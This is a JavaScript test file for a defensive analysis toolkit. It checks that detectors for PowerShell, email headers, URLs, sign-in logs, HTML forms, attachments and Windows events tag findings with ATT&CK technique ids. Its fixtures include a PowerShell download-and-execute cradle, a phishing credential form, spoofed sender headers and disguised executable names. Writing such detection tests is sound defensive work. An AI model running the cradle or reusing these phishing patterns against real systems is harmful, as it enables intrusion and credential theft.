// ATT&CK technique ids attached to findings by the analysis libraries.
import assert from "node:assert/strict";
import { test } from "node:test";

import { decodePowerShell, findFlags } from "../assets/js/lib/powershell.js";
import { analyzeHeaders } from "../assets/js/lib/email.js";
import { analyzeUrl } from "../assets/js/lib/url.js";
import { analyzeSignins } from "../assets/js/lib/entra.js";
import { inspectHtml } from "../assets/js/lib/htmllinks.js";
import { attachmentFlags } from "../assets/js/lib/eml.js";
import { inspectFile } from "../assets/js/lib/fileinspect.js";
import { ENTRIES } from "../assets/js/lib/winref.js";
import { analyzeDomain } from "../assets/js/lib/domains.js";
import { scanText } from "../assets/js/lib/hiddenchars.js";

const ID = /^T\d{4}(\.\d{3})?(, T\d{4}(\.\d{3})?)*$/;
const attackOf = (list, re) => list.find((f) => re.test(f.title ?? f.message ?? f.label ?? ""))?.attack;
const utf16b64 = (s) => Buffer.from(s, "utf16le").toString("base64");

test("attack: PowerShell flags", async () => {
  const flags = findFlags("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a') -w hidden");
  assert.equal(attackOf(flags, /Invoke-Expression/), "T1059.001");
  assert.equal(attackOf(flags, /Downloads content/), "T1105");
  assert.equal(attackOf(flags, /hidden window/), "T1564.003");
  const r = await decodePowerShell(`powershell -enc ${utf16b64("Write-Output 'hello world'")}`);
  assert.equal(attackOf(r.flags, /EncodedCommand/), "T1059.001, T1027");
  for (const f of r.flags) if (f.attack) assert.match(f.attack, ID);
});

test("attack: email headers and URLs", () => {
  const r = analyzeHeaders(`From: "Pay <pay@corp.example>" <x@bad.example>\nReply-To: other@elsewhere.example\nSubject: hi`);
  assert.equal(attackOf(r.findings, /Reply-To/), "T1656");
  assert.equal(attackOf(r.findings, /Display name/), "T1656");
  const u = analyzeUrl("https://files.example/invoice.exe");
  assert.equal(attackOf(u.flags, /Links directly/), "T1204.001");
  assert.equal(attackOf(analyzeUrl("https://xn--crp-qpa.example/").flags, /Punycode/), "T1583.001");
});

test("attack: Entra verdicts", () => {
  const spray = Array.from({ length: 12 }, (_, i) => `2026-11-03T02:14:${String(i).padStart(2, "0")}Z u${i}@corp.example 203.0.113.77 Failure AADSTS50126`).join("\n");
  assert.equal(attackOf(analyzeSignins(spray).verdicts, /Password spray/), "T1110.003");
  const mfa = Array.from({ length: 4 }, (_, i) => `2026-11-04 22:4${i}:00 m.chen@corp.example 192.0.2.150 Failure AADSTS500121`).join("\n");
  assert.equal(attackOf(analyzeSignins(mfa).verdicts, /MFA fatigue/), "T1621");
});

test("attack: HTML links and forms", () => {
  const r = inspectHtml(`<a href="https://bad.example/x">https://www.corp.example/</a><form action="https://198.51.100.7/p" method="post"><input type="password" name="pw"></form>`);
  assert.equal(attackOf(r.findings, /different destination/), "T1566.002");
  assert.equal(attackOf(r.findings, /Credential form/), "T1056.003");
});

test("attack: attachments and files", () => {
  const { flags } = attachmentFlags("invoice.pdf.exe", "application/octet-stream", new Uint8Array([0x4d, 0x5a]));
  assert.equal(attackOf(flags, /Double extension/), "T1036.007");
  const f = inspectFile(new Uint8Array([0x4d, 0x5a, 0x90, 0]), "report\u202Efdp.exe");
  assert.equal(attackOf(f.flags, /right-to-left/), "T1036.002");
});

test("attack: Windows events, homoglyphs, hidden characters", () => {
  const ev = (source, code) => ENTRIES.find((e) => e.source === source && e.code === code)?.attack;
  assert.equal(ev("Security", "1102"), "T1070.001");
  assert.equal(ev("System", "7045"), "T1543.003");
  assert.equal(ev("Security", "4698"), "T1053.005");
  for (const e of ENTRIES) if (e.attack) assert.match(e.attack, ID);
  assert.equal(attackOf(analyzeDomain("xn--80ak6aa92e.example").flags, /Mixes scripts|imitate|Visually/), "T1583.001");
  assert.equal(scanText("invoice_\u202Efdp.exe").findings.find((x) => x.cp === 0x202e)?.attack, "T1036.002");
});
